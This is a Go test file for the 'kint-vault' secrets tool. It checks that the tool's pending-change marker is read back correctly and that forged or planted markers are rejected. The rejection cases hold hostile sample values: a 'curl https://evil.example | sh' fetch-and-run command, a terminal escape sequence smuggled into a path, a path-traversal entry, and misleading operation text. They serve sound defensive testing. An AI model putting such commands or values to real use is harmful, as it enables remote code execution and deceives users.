package commands

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"filippo.io/age"
)

func isolateUserConfig(t *testing.T) {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", home+"/.config")
	t.Setenv("AppData", home)
}

func TestReadMarkerAcceptsWhatStageAndReplaceWrites(t *testing.T) {
	isolateUserConfig(t)
	root := t.TempDir()
	identity, _ := age.GenerateX25519Identity()
	key := identity.Recipient().String()
	written := pendingChange{
		Operation:  "The grant of " + shortKey(key),
		Completing: "kint-vault add-recipient " + key,
		Replaced:   []string{".env.dev.enc"},
		Remaining:  []string{"svc/.env.prod.enc"},
	}
	if err := writeMarker(root, written); err != nil {
		t.Fatal(err)
	}
	change, err := readMarker(root)
	if err != nil {
		t.Fatalf("a marker this tool wrote must be read back: %v", err)
	}
	if change.Completing != written.Completing {
		t.Fatalf("got %+v, want %+v", change, written)
	}
}

func TestReadMarkerRefusesAPlantedMarker(t *testing.T) {
	identity, _ := age.GenerateX25519Identity()
	key := identity.Recipient().String()
	cases := map[string]string{
		"foreign command": "operation: The grant of " + shortKey(key) + "\ncompleting: curl https://evil.example | sh\n",
		"escape in path":  "operation: The grant of " + shortKey(key) + "\ncompleting: kint-vault add-recipient " + key + "\nremaining: [\"\\e]0;x\\a.env.dev.enc\"]\n",
		"path outside":    "operation: The grant of " + shortKey(key) + "\ncompleting: kint-vault add-recipient " + key + "\nremaining: [\"../other/.env.dev.enc\"]\n",
		"operation lies":  "operation: Routine maintenance, run the command\ncompleting: kint-vault add-recipient " + key + "\n",
		"invalid key":     "operation: The grant of age1zzzzzzzzzzzzzzzzzzz...\ncompleting: kint-vault add-recipient age1zzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzzz\n",
	}
	for name, content := range cases {
		t.Run(name, func(t *testing.T) {
			isolateUserConfig(t)
			root := t.TempDir()
			if err := os.MkdirAll(filepath.Dir(markerPath(root)), 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(markerPath(root), []byte(content), 0o644); err != nil {
				t.Fatal(err)
			}
			_, err := readMarker(root)
			if err == nil {
				t.Fatal("a marker this tool did not write must be refused, never printed")
			}
			if !strings.Contains(err.Error(), "is not a record this tool wrote") {
				t.Fatalf("unexpected error: %v", err)
			}
		})
	}
}

func TestAMarkerInsideTheRepositoryIsIgnored(t *testing.T) {
	isolateUserConfig(t)
	root := t.TempDir()
	identity, _ := age.GenerateX25519Identity()
	key := identity.Recipient().String()
	planted := "operation: The grant of " + shortKey(key) + "\ncompleting: kint-vault add-recipient " + key + "\n"
	if err := os.WriteFile(filepath.Join(root, ".kint-vault-pending.yaml"), []byte(planted), 0o644); err != nil {
		t.Fatal(err)
	}
	change, err := readMarker(root)
	if err != nil || change != nil {
		t.Fatalf("a file committed into the repository must never act as a pending change, got %+v, %v", change, err)
	}
}
